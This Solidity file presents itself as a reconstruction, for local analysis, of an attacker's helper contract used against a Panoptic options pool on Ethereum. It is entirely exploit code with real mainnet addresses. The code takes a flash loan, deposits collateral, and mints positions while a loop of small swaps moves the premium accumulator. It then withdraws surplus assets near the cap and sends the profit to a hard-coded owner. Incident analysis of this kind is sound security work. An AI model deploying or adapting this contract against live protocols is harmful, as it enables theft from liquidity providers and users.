// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @dev Minimal interfaces for the reconstructed historical helper. Custom Panoptic
///      types are ABI-encoded as their underlying uint256/int256 types.
interface IHelperERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface IHelperPanopticPool {
    function collateralToken0() external view returns (address);
    function collateralToken1() external view returns (address);
    function SFPM() external view returns (address);
    function poolId() external view returns (uint64);

    function dispatch(
        uint256[] calldata positionIdList,
        uint256[] calldata finalPositionIdList,
        uint128[] calldata positionSizes,
        int24[3][] calldata tickAndSpreadLimits,
        bool usePremiaAsCollateral,
        uint256 builderCode
    ) external;
}

interface IHelperCollateral {
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function getPoolData()
        external
        view
        returns (uint256 depositedAssets, uint256 insideAMM, uint256 creditedShares, uint256 currentPoolUtilization);
    function convertToAssets(uint256 shares) external view returns (uint256 assets);
    function assetsOf(address owner) external view returns (uint256 assets);
    function withdraw(
        uint256 assets,
        address receiver,
        address owner,
        uint256[] calldata positionIdList,
        bool usePremiaAsCollateral
    ) external returns (uint256 shares);
}

interface IHelperSFPM {
    function mintTokenizedPosition(
        bytes calldata poolKey,
        uint256 tokenId,
        uint128 positionSize,
        int24 slippageTickLimitLow,
        int24 slippageTickLimitHigh
    ) external returns (uint256[4] memory collectedByLeg, int256 totalMoved, int24 finalTick);
}

interface IHelperUniswapPool {
    function slot0()
        external
        view
        returns (
            uint160 sqrtPriceX96,
            int24 tick,
            uint16 observationIndex,
            uint16 observationCardinality,
            uint16 observationCardinalityNext,
            uint8 feeProtocol,
            bool unlocked
        );

    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
}

interface IHelperVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface IHelperRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external returns (uint256 amountOut);
}

/// @notice Reconstruction of the attacker helper, not of the Panoptic contracts.
/// @dev Candidate source supplied for local analysis and checked against public trace
///      calldata. It is not verified original source and is not claimed to be
///      bytecode-equivalent. No deployment or broadcast is performed by this file.
///      Corrections to the initial draft are documented inline: SFPM bytes poolKey,
///      router struct ABI, and trace-matched withdrawal order/amount.
contract PanopticHelper {
    address constant OWNER = 0xaDAA9dE625C73eC8565290497A532ce9af2Fa798;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant UNISWAP_POOL = 0x88e6A0c2dDD26FEEb64F039a2c41296FcB3f5640;
    address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;

    address pool; // slot 0: Panoptic pool argument to run()
    address collateral0; // slot 1: USDC collateral tracker
    address collateral1; // slot 2: WETH collateral tracker
    address sfpm; // slot 3, bytes 0-19
    uint64 poolId; // slot 3, bytes 20-27
    int24 strike; // slot 3, bytes 28-30

    function run(address panopticPool) external {
        require(msg.sender == OWNER, "owner");
        pool = panopticPool;
        collateral0 = IHelperPanopticPool(pool).collateralToken0();
        collateral1 = IHelperPanopticPool(pool).collateralToken1();
        sfpm = IHelperPanopticPool(pool).SFPM();
        poolId = IHelperPanopticPool(pool).poolId();

        // The four approval pairs used by the historical helper.
        _resetApprove(USDC, collateral0);
        _resetApprove(WETH, collateral1);
        _resetApprove(USDC, sfpm);
        _resetApprove(WETH, sfpm);

        address[] memory tokens = new address[](2);
        tokens[0] = USDC;
        tokens[1] = WETH;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 207_500_000_000; // 207,500 USDC
        amounts[1] = 101.5 ether; // 101.5 WETH
        IHelperVault(VAULT).flashLoan(address(this), tokens, amounts, "");

        uint256 wethLeft = IHelperERC20(WETH).balanceOf(address(this));
        if (wethLeft != 0) {
            _resetApprove(WETH, ROUTER);
            IHelperRouter.ExactInputSingleParams memory params = IHelperRouter.ExactInputSingleParams({
                tokenIn: WETH,
                tokenOut: USDC,
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: wethLeft,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            });
            IHelperRouter(ROUTER).exactInputSingle(params);
        }

        uint256 usdcLeft = IHelperERC20(USDC).balanceOf(address(this));
        if (usdcLeft != 0) require(IHelperERC20(USDC).transfer(OWNER, usdcLeft), "token");
    }

    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata feeAmounts,
        bytes calldata
    ) external {
        require(msg.sender == VAULT, "vault");

        (, int24 tick,,,,,) = IHelperUniswapPool(UNISWAP_POOL).slot0();
        strike = _nearestSpacing(tick);

        IHelperCollateral(collateral0).deposit(190_000_000_000, address(this)); // 190,000 USDC
        // Trace calldata is 0x52663ccab1e1c0000 = 95e18. The shorter
        // decompiler literal 0x52663ccab1e1c000 would be 5.9375e18; it is not used.
        IHelperCollateral(collateral1).deposit(95 ether, address(this)); // 95 WETH

        uint256[] memory ids = new uint256[](0);
        ids = _mint(ids, 400_000_000, _leg(2, 0, 0, 0, 4)); // T0
        _swap(0.65 ether, false); // WETH -> USDC
        _swap(975_000_000, true); // 975 USDC -> WETH
        ids = _mint(ids, 240_000_000, _leg(5, 0, 0, 0, 4)); // T1

        for (uint256 i; i < 30; ++i) {
            _swap(80_000, false); // 80,000 wei WETH
            IHelperSFPM(sfpm).mintTokenizedPosition(_poolKey(), _leg(7, 0, 0, 1, 4), 850_000, -800_000, 800_000);
        }

        // Same-size T0 dispatch settles and snapshots the live accumulator.
        uint256[] memory touched = new uint256[](1);
        touched[0] = _leg(2, 0, 0, 0, 4);
        uint128[] memory sizes = new uint128[](1);
        sizes[0] = 400_000_000;
        IHelperPanopticPool(pool).dispatch(touched, ids, sizes, _limits(), true, 0);

        ids = _mint(ids, 259_259, _leg(9, 0, 0, 0, 4)); // T2
        ids = _mintWidth0FromSurplus(ids);
        _withdrawBoth(ids);

        if (amounts[0] + feeAmounts[0] != 0) {
            require(IHelperERC20(USDC).transfer(VAULT, amounts[0] + feeAmounts[0]), "token");
        }
        if (amounts[1] + feeAmounts[1] != 0) {
            require(IHelperERC20(WETH).transfer(VAULT, amounts[1] + feeAmounts[1]), "token");
        }
    }

    /// @dev Pure reconstruction helpers exposed for local regression tests.
    function nearestSpacing(int24 tick, int24 spacing) external pure returns (int24) {
        return _nearestSpacing(tick, spacing);
    }

    function leg(uint256 ratio, uint256 asset, uint256 isLong, uint256 tokenType, uint256 width, int24 tick, uint64 id)
        external
        pure
        returns (uint256)
    {
        return _encodeLeg(ratio, asset, isLong, tokenType, width, tick, id);
    }

    function withdrawAmount(uint256 depositedAssets, uint256 creditedAssets, uint256 ownerAssets)
        external
        pure
        returns (uint256)
    {
        return _withdrawAmount(depositedAssets, creditedAssets, ownerAssets);
    }

    function surplusAmount(uint256 depositedAssets, uint256 creditedAssets, uint256 reserve)
        external
        pure
        returns (uint256)
    {
        return _surplusAmount(depositedAssets, creditedAssets, reserve);
    }

    function poolKey() external pure returns (bytes memory) {
        return _poolKey();
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155Received.selector;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == UNISWAP_POOL, "pool");
        if (amount0Delta > 0) require(IHelperERC20(USDC).transfer(msg.sender, uint256(amount0Delta)), "token");
        if (amount1Delta > 0) require(IHelperERC20(WETH).transfer(msg.sender, uint256(amount1Delta)), "token");
    }

    fallback() external payable {
        revert();
    }

    function _resetApprove(address token, address spender) internal {
        require(IHelperERC20(token).approve(spender, 0), "token");
        require(IHelperERC20(token).approve(spender, type(uint256).max), "token");
    }

    /// @dev asset:bit0, optionRatio:bits1-7, isLong:bit8, tokenType:bit9,
    ///      riskPartner:bits10-11, strike:bits12-35, width:bits36-47.
    function _leg(uint256 ratio, uint256 asset, uint256 isLong, uint256 tokenType, uint256 width)
        internal
        view
        returns (uint256)
    {
        return _encodeLeg(ratio, asset, isLong, tokenType, width, strike, poolId);
    }

    function _encodeLeg(
        uint256 ratio,
        uint256 asset,
        uint256 isLong,
        uint256 tokenType,
        uint256 width,
        int24 tick,
        uint64 id
    ) internal pure returns (uint256) {
        uint256 encodedLeg = asset | (ratio << 1) | (isLong << 8) | (tokenType << 9) | (uint256(uint24(tick)) << 12)
            | (width << 36);
        return (encodedLeg << 64) | uint256(id);
    }

    function _mint(uint256[] memory open, uint128 size, uint256 tokenId) internal returns (uint256[] memory next) {
        next = new uint256[](open.length + 1);
        for (uint256 i; i < open.length; ++i) {
            next[i] = open[i];
        }
        next[open.length] = tokenId;

        uint256[] memory touched = new uint256[](1);
        touched[0] = tokenId;
        uint128[] memory sizes = new uint128[](1);
        sizes[0] = size;
        IHelperPanopticPool(pool).dispatch(touched, next, sizes, _limits(), true, 0);
    }

    function _mintWidth0FromSurplus(uint256[] memory open) internal returns (uint256[] memory) {
        // Both snapshots and conversions precede either width-0 dispatch in the trace.
        (uint256 a0,, uint256 s0,) = IHelperCollateral(collateral0).getPoolData();
        (uint256 a1,, uint256 s1,) = IHelperCollateral(collateral1).getPoolData();
        uint256 credited0 = IHelperCollateral(collateral0).convertToAssets(s0);
        uint256 credited1 = IHelperCollateral(collateral1).convertToAssets(s1);
        uint256 free0 = _surplusAmount(a0, credited0, 170_000_000_000);
        uint256 free1 = _surplusAmount(a1, credited1, 80 ether);

        if (free0 != 0) open = _mint(open, uint128(free0), _leg(1, 0, 0, 0, 0)); // T3
        if (free1 == 0) return open;
        return _mint(open, uint128(free1), _leg(1, 1, 0, 1, 0)); // T4
    }

    function _surplusAmount(uint256 depositedAssets, uint256 creditedAssets, uint256 reserve)
        internal
        pure
        returns (uint256)
    {
        return depositedAssets - creditedAssets - reserve;
    }

    function _withdrawBoth(uint256[] memory open) internal {
        // Public trace order: USDC action 1341, then WETH action 1407.
        _withdraw(collateral0, open);
        _withdraw(collateral1, open);
    }

    function _withdraw(address token, uint256[] memory open) internal {
        (uint256 depositedAssets,, uint256 creditedShares,) = IHelperCollateral(token).getPoolData();
        uint256 creditedAssets = IHelperCollateral(token).convertToAssets(creditedShares);
        uint256 ownerAssets = IHelperCollateral(token).assetsOf(address(this));
        uint256 amount = _withdrawAmount(depositedAssets, creditedAssets, ownerAssets);
        if (amount == 0) return;
        IHelperCollateral(token).withdraw(amount, address(this), address(this), open, true);
    }

    /// @dev The helper leaves one additional raw unit below the tracker's A-1-C cap.
    ///      Checked subtraction intentionally mirrors the helper's SafeSub behavior.
    function _withdrawAmount(uint256 depositedAssets, uint256 creditedAssets, uint256 ownerAssets)
        internal
        pure
        returns (uint256)
    {
        uint256 available = depositedAssets - 2 - creditedAssets;
        return available < ownerAssets ? available : ownerAssets;
    }

    function _nearestSpacing(int24 tick) internal pure returns (int24) {
        return _nearestSpacing(tick, 10);
    }

    function _nearestSpacing(int24 tick, int24 spacing) internal pure returns (int24) {
        require(spacing > 0, "spacing");
        int24 compressed = tick / spacing;
        if (tick < 0 && tick % spacing != 0) compressed -= 1; // floor, not truncation toward zero
        int24 floored = compressed * spacing;
        int24 remainder = tick - floored;
        if (remainder * 2 >= spacing) floored += spacing; // nearest; ties go up
        return floored;
    }

    function _swap(uint256 amount, bool zeroForOne) internal {
        uint160 limit = zeroForOne
            ? uint160(4_295_128_740)  // MIN_SQRT_RATIO + 1
            : uint160(1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341); // MAX - 1
        IHelperUniswapPool(UNISWAP_POOL).swap(address(this), zeroForOne, int256(amount), limit, "");
    }

    function _poolKey() internal pure returns (bytes memory) {
        // V3 trace calldata carries one ABI word containing the pool address.
        return abi.encode(UNISWAP_POOL);
    }

    function _limits() internal pure returns (int24[3][] memory limits) {
        limits = new int24[3][](1);
        limits[0] = [int24(-800_000), int24(800_000), int24(0)];
    }
}
